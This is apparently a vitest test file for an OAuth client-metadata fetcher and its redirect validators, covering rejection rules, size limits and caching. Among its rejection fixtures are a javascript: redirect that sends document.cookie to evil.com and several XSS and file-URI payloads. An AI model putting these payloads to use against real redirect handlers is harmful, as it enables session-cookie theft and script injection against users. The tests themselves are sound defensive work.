import {
	CHATGPT,
	CHATGPT_DOCUMENT,
	CHATGPT_REDIRECT,
	ORIGIN,
	serveDocument,
	unlimited,
} from "@test/oauth";
import { msOf, type OAuthClientId, OAuthClientIdSchema } from "@xhire/common";
import { times } from "remeda";
import { afterEach, describe, expect, it, vi } from "vitest";

import { fetchClient, isListedRedirect, isSafeRedirect, type OAuthClient } from "@/oauth/client";

/** The apps asking to act as a user, read from their documents (src/oauth/client.ts). */

/** As many apps as client.ts keeps at once. */
const MAX_KEPT_CLIENTS = 100;

afterEach(() => {
	vi.unstubAllGlobals();
	vi.useRealTimers();
});

/** The app at `id` read for us, at ORIGIN, the limit never reached unless told. */
function read(id: OAuthClientId = CHATGPT, allowFetch = unlimited) {
	return fetchClient({ id, origin: ORIGIN, allowFetch });
}

/**
 * An app of its own for a test of what is kept, as what one test keeps stays for the next:
 *   appAt("max-age") → https://max-age.example/client.json
 */
function appAt(name: string): OAuthClientId {
	return OAuthClientIdSchema.parse(`https://${name}.example/client.json`);
}

/** Its server answers with its document, with these headers. */
function serveApp({ id, headers }: { id: OAuthClientId; headers: Record<string, string> }) {
	return serveDocument({ body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_id: id }), headers });
}

/**
 * The apps read one at a time, so they are kept in order:
 *   [app-0 … app-100] → app-0 kept first, app-100 last, pushing app-0 out
 */
async function readInOrder(ids: OAuthClientId[]): Promise<void> {
	const [id, ...rest] = ids;
	if (id === undefined) return;
	await read(id);
	return readInOrder(rest);
}

describe("fetchClient", () => {
	it("reads the app's name, host and redirects, never following a redirect", async () => {
		const fetch = serveDocument();

		expect(await read()).toEqual({
			id: CHATGPT,
			name: "ChatGPT",
			host: "chatgpt.com",
			redirectUris: [CHATGPT_REDIRECT],
		});
		const [url, init] = fetch.mock.calls.at(0) ?? [];
		expect(url).toBe(CHATGPT);
		expect(init).toMatchObject({ redirect: "manual", signal: expect.any(AbortSignal) });
	});

	it.each([
		["no name", undefined],
		["a blank name", "  "],
		["a name that is no text", 42],
	])("names an app that gives %s by its host", async (_, name) => {
		serveDocument({ body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: name }) });
		expect(await read()).toMatchObject({ name: "chatgpt.com" });
	});

	it("reads an app that names no way to sign in at the token endpoint", async () => {
		serveDocument({
			body: JSON.stringify({ ...CHATGPT_DOCUMENT, token_endpoint_auth_method: undefined }),
		});
		expect(await read()).toMatchObject({ id: CHATGPT });
	});

	it.each([
		["an error status", JSON.stringify(CHATGPT_DOCUMENT), 404],
		["a redirect", "", 302],
		["over 5 KB", JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: "a".repeat(5_000) }), 200],
		["no JSON", "<html></html>", 200],
		["no redirects", JSON.stringify({ ...CHATGPT_DOCUMENT, redirect_uris: undefined }), 200],
		["an empty list of redirects", JSON.stringify({ ...CHATGPT_DOCUMENT, redirect_uris: [] }), 200],
		[
			"a script among its redirects",
			JSON.stringify({
				...CHATGPT_DOCUMENT,
				redirect_uris: [CHATGPT_REDIRECT, "javascript:fetch('//evil.com/'+document.cookie)//"],
			}),
			200,
		],
		[
			"a secret to sign in with",
			JSON.stringify({ ...CHATGPT_DOCUMENT, token_endpoint_auth_method: "client_secret_post" }),
			200,
		],
		[
			"a key to sign in with",
			JSON.stringify({ ...CHATGPT_DOCUMENT, token_endpoint_auth_method: "private_key_jwt" }),
			200,
		],
		["a published secret", JSON.stringify({ ...CHATGPT_DOCUMENT, client_secret: "s3cr3t" }), 200],
		[
			"another client_id",
			JSON.stringify({ ...CHATGPT_DOCUMENT, client_id: "https://evil.com" }),
			200,
		],
	])("reads no app from %s", async (_, text, status) => {
		serveDocument({ body: text, status });
		expect(await read()).toBeNull();
	});

	it.each([
		["no path", "https://chatgpt.com/"],
		["a user and password", "https://galal:pw@chatgpt.com/oauth/client.json"],
		["a fragment", "https://chatgpt.com/oauth/client.json#app"],
		["an empty fragment", "https://chatgpt.com/oauth/client.json#"],
		["an IPv4 host", "https://203.0.113.7/oauth/client.json"],
		["an IPv4 host typed as a number", "https://3405803783/oauth/client.json"],
		["an IPv6 host", "https://[2001:db8::1]/oauth/client.json"],
		["a dot segment", "https://chatgpt.com/oauth/../client.json"],
		["a host in capitals", "https://ChatGPT.com/oauth/client.json"],
		["our own origin", `${ORIGIN}/oauth/client.json`],
	])("reads no app, and never fetches, for a client_id with %s", async (_, id) => {
		const fetch = serveDocument();

		expect(await read(OAuthClientIdSchema.parse(id))).toBeNull();
		expect(fetch).not.toHaveBeenCalled();
	});

	it("reads no app, and never fetches, over the limit", async () => {
		const fetch = serveDocument();

		expect(await read(CHATGPT, async () => false)).toBeNull();
		expect(fetch).not.toHaveBeenCalled();
	});

	it("reads a document of 5 KB to the byte", async () => {
		const short = JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: "" });
		const name = "a".repeat(5_000 - short.length);
		serveDocument({ body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: name }) });

		expect(await read()).toMatchObject({ name });
	});

	it("reads no app from a document over 5 KB in bytes, though under it in characters", async () => {
		/** 2,600 characters of 2 bytes each: over 5,200 bytes. */
		serveDocument({
			body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: "é".repeat(2_600) }),
		});
		expect(await read()).toBeNull();
	});

	it("reads no app whose server says it sends over 5 KB", async () => {
		serveDocument({ headers: { "content-length": "6000" } });
		expect(await read()).toBeNull();
	});

	it("cuts off a document past 5 KB as it streams in, whatever size it gave", async () => {
		/** Two chunks of 3,000 bytes, the second past the 5 KB, with no size given. */
		const chunk = new TextEncoder().encode(" ".repeat(3_000));
		const body = new ReadableStream<Uint8Array>({
			start(controller) {
				controller.enqueue(chunk);
				controller.enqueue(chunk);
				controller.close();
			},
		});
		vi.stubGlobal("fetch", vi.fn().mockResolvedValue(new Response(body)));

		expect(await read()).toBeNull();
	});

	it("reads no app from an answer with no body", async () => {
		vi.stubGlobal("fetch", vi.fn().mockResolvedValue(new Response(null)));
		expect(await read()).toBeNull();
	});

	it("reads no app when its server does not answer", async () => {
		vi.stubGlobal("fetch", vi.fn().mockRejectedValue(new Error("timed out")));
		expect(await read()).toBeNull();
	});
});

describe("fetchClient's copies", () => {
	it("keeps an app 5 minutes when its server says nothing, counting only the read", async () => {
		vi.useFakeTimers({ toFake: ["Date"] });
		const id = appAt("unsaid");
		const fetch = serveApp({ id, headers: {} });
		const allowFetch = vi.fn(unlimited);

		await read(id, allowFetch);
		vi.setSystemTime(Date.now() + msOf("5m") - 1);
		expect(await read(id, allowFetch)).toMatchObject({ id });
		expect(fetch).toHaveBeenCalledTimes(1);
		expect(allowFetch).toHaveBeenCalledTimes(1);

		vi.setSystemTime(Date.now() + 1);
		await read(id, allowFetch);
		expect(fetch).toHaveBeenCalledTimes(2);
	});

	it.each([
		["its max-age", "public, max-age=60", msOf("60s")],
		["10 minutes at most", "max-age=86400", msOf("10m")],
		["5 minutes when it gives no max-age", "public", msOf("5m")],
	])("keeps an app %s", async (_, cacheControl, lifetime) => {
		vi.useFakeTimers({ toFake: ["Date"] });
		const id = appAt(`kept-${lifetime}`);
		const fetch = serveApp({ id, headers: { "cache-control": cacheControl } });

		await read(id);
		vi.setSystemTime(Date.now() + lifetime - 1);
		await read(id);
		expect(fetch).toHaveBeenCalledTimes(1);

		vi.setSystemTime(Date.now() + 1);
		await read(id);
		expect(fetch).toHaveBeenCalledTimes(2);
	});

	it.each([
		["no-store", "no-store"],
		["No-Cache", "no-cache"],
		["max-age=0", "zero"],
		["max-age=soon", "soon"],
		["max-age=-5", "negative"],
	])("keeps no app served with %s", async (cacheControl, name) => {
		const id = appAt(`unkept-${name}`);
		const fetch = serveApp({ id, headers: { "cache-control": cacheControl } });

		await read(id);
		await read(id);
		expect(fetch).toHaveBeenCalledTimes(2);
	});

	it("drops the app kept longest ago when 100 are kept", async () => {
		const ids = times(MAX_KEPT_CLIENTS + 1, (index) => appAt(`app-${index}`));
		const fetch = vi.fn(
			async (url: string) => new Response(JSON.stringify({ ...CHATGPT_DOCUMENT, client_id: url })),
		);
		vi.stubGlobal("fetch", fetch);

		await readInOrder(ids);
		fetch.mockClear();
		await read(appAt("app-1"));
		expect(fetch).not.toHaveBeenCalled();
		await read(appAt("app-0"));
		expect(fetch).toHaveBeenCalledTimes(1);
	});
});

describe("isSafeRedirect", () => {
	it.each([
		CHATGPT_REDIRECT,
		"http://localhost:3118/callback",
		"http://127.0.0.1/callback",
		"http://[::1]:51004/callback",
		"com.example.app:/oauth2redirect",
	])("takes %s", (uri) => {
		expect(isSafeRedirect(uri)).toBe(true);
	});

	it.each([
		"javascript:alert(1)//",
		"JavaScript:alert(1)//",
		"data:text/html,<script>alert(1)</script>",
		"vbscript:msgbox(1)",
		"file:///etc/passwd",
		"blob:https://xhire.net/9b1e",
		"http://evil.com/callback",
		"http://localhost.evil.com/callback",
		"cursor://callback",
		"https://chatgpt.com/callback#token",
		"not a url",
	])("refuses %s", (uri) => {
		expect(isSafeRedirect(uri)).toBe(false);
	});
});

describe("isListedRedirect", () => {
	/** An app listing one address of its own, and a loopback one for a native client. */
	const client: OAuthClient = {
		id: CHATGPT,
		name: "ChatGPT",
		host: "chatgpt.com",
		redirectUris: [CHATGPT_REDIRECT, "http://localhost/callback", "http://[::1]/callback", "nope"],
	};

	it.each([
		CHATGPT_REDIRECT,
		"http://localhost:3118/callback",
		"http://localhost/callback",
		"http://[::1]:51004/callback",
	])("takes %s", (redirectUri) => {
		expect(isListedRedirect({ client, redirectUri })).toBe(true);
	});

	it.each([
		"https://chatgpt.com/other",
		"http://localhost:3118/other",
		"http://127.0.0.1:3118/callback",
		"https://localhost:3118/callback",
		"http://localhost:3118/callback?next=evil",
		"not a url",
	])("refuses %s", (redirectUri) => {
		expect(isListedRedirect({ client, redirectUri })).toBe(false);
	});

	it("takes no port but the listed one for an https address", () => {
		const listed = { ...client, redirectUris: ["https://localhost/callback"] };
		expect(
			isListedRedirect({ client: listed, redirectUri: "https://localhost:3118/callback" }),
		).toBe(false);
	});
});
